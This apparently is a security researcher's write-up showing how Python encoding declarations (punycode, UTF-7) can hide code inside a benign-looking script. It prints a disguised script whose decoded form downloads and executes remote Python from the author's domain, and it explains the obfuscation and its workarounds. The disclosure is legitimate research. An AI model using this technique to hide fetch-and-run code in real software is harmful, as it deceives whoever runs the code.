# The weird code

> **The punycode version is broken since Python 3.14.1.** Use Python 3.14.0 or older to try it. The same trick still works with UTF-7, and might work again in Python 3.16 with punycode; see [below](#python-3141-broke-it).
>
> Currently, all `coding=punycode` source files are broken, including benign ones. Python now also decodes the first line on its own to check it, but punycode only makes sense as a whole. Since a newline character at the end is always included when parsing the first line, it can never form valid punycode -- even if we add another footer to the first line.
> It might work again in Python 3.16: the code that reads source files was rewritten, and what is left is a [bug in the punycode decoder](https://github.com/python/cpython/issues/160308) that already has a [proposed fix](https://github.com/python/cpython/pull/162349).
> However, the decoding slightly changed: Now the punycode offset starts counting from the first character in the file instead of the first character in the line after the coding declaration. Thus, I added another encoder that works around this issue by hiding the code twice: Once assuming the count includes the first line and once assuming it doesn't. To ensure this doesn't break anything, the other (now invalid) characters are decoded into a comment.
>
> | File | up to 3.14.0 | 3.14.1 to 3.15 | 3.16 with [the fix](https://github.com/python/cpython/pull/162349) |
> |---|---|---|---|
> | `weird_code.py` (punycode, explained here) | yes | no | no |
> | `weird_code_both.py` (punycode, hidden twice) | yes | no | yes |
> | `weird_code_utf7.py` (UTF-7) | yes | yes | yes |
> 
> Below is the original explanation (only updated to point towards my new domain and fixed typos), followed by a short section explaining what changed with Python 3.14.1 and what we can do about it.

This is a demonstration that the encoding declarations ( https://docs.python.org/3/reference/lexical_analysis.html#encoding-declarations ) of python in conjunction with punycode encoding can be used to craft malicious code snippets that look benign.

## Demonstration Code

Running it downloads and executes https://lorenz.hetterich.me/puny, which only prints a message.

The code: <br>
(Note: copying this code may break it as described at the bottom of `The encoding used in the code`)

```py
#They say codying is fun, but I like puns, so when I code, coding!=funnycode, but coding=punycode! ... anyways, here is some nice python code :)

I="I"
love="love"
python="python"

print(I, love, python)

# shift cipher!
def shift_cipher(s, key):
    return ("".join(chr((ord(c) + key) % 128) for c in s))

# this string is super secret, so I encrypted it!
secret="ymnx%nx%f%xjhwjy%rjxxflj&"

print(shift_cipher(secret, -5))

# I love python comments, so I put one more here with some crap <3:
# here is some crap: -47415qpygaa76ea29ah9daca59abba63qeacacc99aac564bgytpa49apniaj31bdb39aaeadfbacegc34jfad70bbz95jaoh61b9a29aial60blafcj0a49awafs71bqobfoogm81bct33bmavana42bjap0b34jtooo0990qz0aa340g
```


## What does it do?
Lines with comments don't matter, right? <br>
So let's look at the code without comments first:

```py
I="I"
love="love"
python="python"

print(I, love, python)

def shift_cipher(s, key):
    return ("".join(chr((ord(c) + key) % 128) for c in s))

secret="ymnx%nx%f%xjhwjy%rjxxflj&"

print(shift_cipher(secret, -5))
```

Up to `print(I, love, python)` it is quite obvious: <br>
We just assign three variables and print them.
In python, printing multiple values with a single call to `print` will separate them with a space.
So we get:

```
I love python
```

Next up is the `shift_cipher` function.
As the name indicates, it takes the character code of every character of the provided string and adds the key to it.
Then, ensures that it is between `0` and `127` (some ascii character) and converts it back to a character.

If we called `shift_cipher("abz", 1)` we would get `"bc{"` (`"{"` just happens to be the next character after `"z"`).

So if we shift `"ymnx%nx%f%xjhwjy%rjxxflj&"` by `-5`, we just have to look up the characters in an ascii table and subtract `5` and look at the character we get from that.
If we were to reach negative numbers we would have to wrap around starting at `127`.
But that never happens.

So, we expect the code to print `this is a secret message!`.


## But what does it REALLY do?

See, python is weird.
Comments are not always comments.
Especially in the first two lines, you can use comments to indicate how the python interpreter should do some things.


### Encoding

One thing you can specify is the encoding (the way characters are encoded. This is relevant as soon as you have characters that are bigger than 255 and thus cannot be represented in a single byte.).
By default, python is supposed to use `utf-8` (but I'm not sure this is the case on Windows.) - the most sensible encoding to use!
But if we want something else, we can add a comment in the first line specifying a different encoding like this:

```py
# coding=latin-1
```

More specifically it can also be in the second line, if the first line is a comment.
And, the interpreter searches for the following pattern: `coding[=:]\s*([-\w.]+)` - meaning `coding` followed directly by `=` or `:`, then an arbitrary amount of whitespace characters followed by an arbitrary amount (but at least one) of `.`, `-`, or characters that match `\w` (`a-z`, `A-Z`, `0-9`, and `_`).
One important observation: The interpreter searches this pattern ANYWHERE in the line, so the line can also contain a lot of other stuff apart from it.


### The encoding used in the code

So if we look through the first line of the script, we can find `coding=punycode` which matches the pattern!
So we use `punycode` to encode the file?
What is that?

You may know that Internet domains can contain emoji characters now (e.g., `i❤️.ws` is a valid domain).
However, everything that makes up the backbones of the internet can basically only handle ascii characters.
So punycode was invented to encode arbitrary emojis etc. in ascii strings.
Here is a link to wikipedia explaining it a bit (we will cover the important parts below anyways though): https://en.wikipedia.org/wiki/Punycode
For instance, `i❤️.ws` would be encoded as `xn--i-7iq.ws`.

The important parts of punycode encoding to understand the script is:
1. it keeps ascii characters the same and doesn't touch them
2. it removes all non-ascii characters but adds information on how to add them back in at the end of the encoded file
3. to mark the beginning of where the information to add characters back in starts, it adds a `-` character just before.

So after the last `-` character, there will be information on how to insert special characters into the script.

The reason this code may not work if you copy paste it around is that changes to whitespace or newlines (which are sometimes made by text editors) matter to the punycode encoding and will break the code.


### Looking at the ACTUAL code

I don't really understand the details of the encoding, but we can decode the script using python (this script just removes the first line containing the comment and decodes the rest using punycode):

```py
import sys
print((b"\n" + b"\n".join(open(sys.argv[1], "rb").read().split(b"\n")[1:])).decode("punycode"))
```

We get the following code (see `decoded.py`):

```py


I="I"
love="love"
python="python"

print(I, love, python)

# shift cipher!
def shift_cipher(s, key):
    return ｅｘｅｃ("".join(chr((ord(c) + key) % 128) for c in s))

# this string is super secret, so I encrypted it!
secret="﩮全冀充勺啕逸喙勺况况﩮逸勉勺頻勇喙頻喝啕逸辶喝逸充﨏頻墳頻難鶴充勉喙勺况充冀頻侀鶴﨧舘啕啕冀喝憎勤勤况充勺頻侀奔勉舘頻啕啕頻勺﩮難舘勉全頻勤冀喙侀奄﨧郞勉勺頻辶響鶴郞勉響頻難充響頻鶴郞郞﨨ymnx%nx%f%xjhwjy%rjxxflj&"

print(shift_cipher(secret, -5))

# I love python comments, so I put one more here with some crap <3:
# here is some crap: 
```

One other thing important in python is that unicode characters that are letters (for example `ｅ`) are treated like their ascii counterparts (in this case `e`) for variable names.
So `ｅｘｅｃ` is the same as `exec`, but it disappears to the end of the file when encoding with punycode.

If you are new to python, `exec` basically takes a string and executes it as python code.
And `shift_cipher` no longer just decrypts the given string, but it also executes the result.
So if we give it ("encrypted") evil code, we may be in trouble.

We now also see that `secret` actually contains a whole lot of unicode characters, but what happens if we put them through `shift_cipher`?

The short answer is: Those symbols are chosen such that subtracting `5` from them does not convert them to usable code, but the `% 128` is also needed to make them useful.
With the `% 128` I can ensure that I can convert a unicode character that will be removed by punycode encoding and put at the end to any ascii character I want.
Thus, I can make `shift_cipher` execute whatever python code I want after decrypting it without any characters in the python script changing except for the comment in the last line.

So what did I put into the string?
Let's decode it:

```py
import urllib.request as o
exec(o.urlopen("https://lorenz.hetterich.me/puny").read().decode())#
```

This is bad!
The script sends a request to `https://lorenz.hetterich.me/puny` and executes whatever it gets back.
So I basically can send arbitrary malicious python code and it gets executed!


## Python 3.14.1 broke it!

Since Python version 3.14.1, [a fix for non-UTF-8 shebangs](https://github.com/python/cpython/pull/139481) causes the first line of a file to be decoded on its own using the file's encoding.
For most encodings, this is fine, since a single line can be decoded on its own.
But since punycode appends important information as a footer to the end of the whole encoded content, just decoding the first line misses this footer and fails to decode.
At first, I thought this was fixable since we can just inject a footer into the first line as well, so it would also decode fine on its own.
Unfortunately, this does not work since the punycode decoder is called with the first line including the terminating newline character, and that character is never valid in a punycode footer, so decoding always fails.
(Even a script with a single line would not work since python appends the newline before parsing it in that case. Also newline trickery seems to be converted to normal newlines before parsing. If there is still an edge case that allows this to work, please let me know!)

Thus, it is impossible to use encoding declarations to produce valid punycode encoded python scripts since version 3.14.1.


### UTF-7 still works

While punycode no longer works since python 3.14.1, UTF-7 still works!
In UTF-7, everything between `+` and `-` is base64 of UTF-16 text. So `+AAo-` is a line break, even inside a comment: So we can break the comment and start a new line of code.
For good measure, we also encode characters that would be valid in UTF-7 to further hide the actual code.
`weird_code_utf7.py` hides the malicious code inside the last comment (created by `generator_utf7.py`).
Unlike punycode, UTF-7 can be decoded line by line, so parsing the first line on its own doesn't break and it still works with current Python versions.
Also, `UTF-7` can be shortened to just `u7`.

A harmless example:

```py
# coding=utf-7
print("looks harmless")
# some crap: +AAoAcAByAGkAbgB0ACgAIgBoAGkAZABkAGUAbgAgAGMAbwBkAGUAIAByAGEAbgAiACk-
```

### Punycode for old and new Python versions

Old versions decode everything after the first line. 
Python 3.16 decodes the whole file, including the first line.
Punycode stores each hidden character as one number that contains both the character and its position, and the result depends on the length of the text. 
So with one more line, the same numbers give different characters in different places.

`weird_code_both.py` hides everything twice: Each number puts a useful character in the right place for one of the two cases, and lands in a commented line in the other (created by `generator_both.py`).
Tested with Python 3.9, 3.13, 3.14.0, and 3.16.0a3 with a fixed punycode decoder ([proposed fix](https://github.com/python/cpython/pull/162349)).
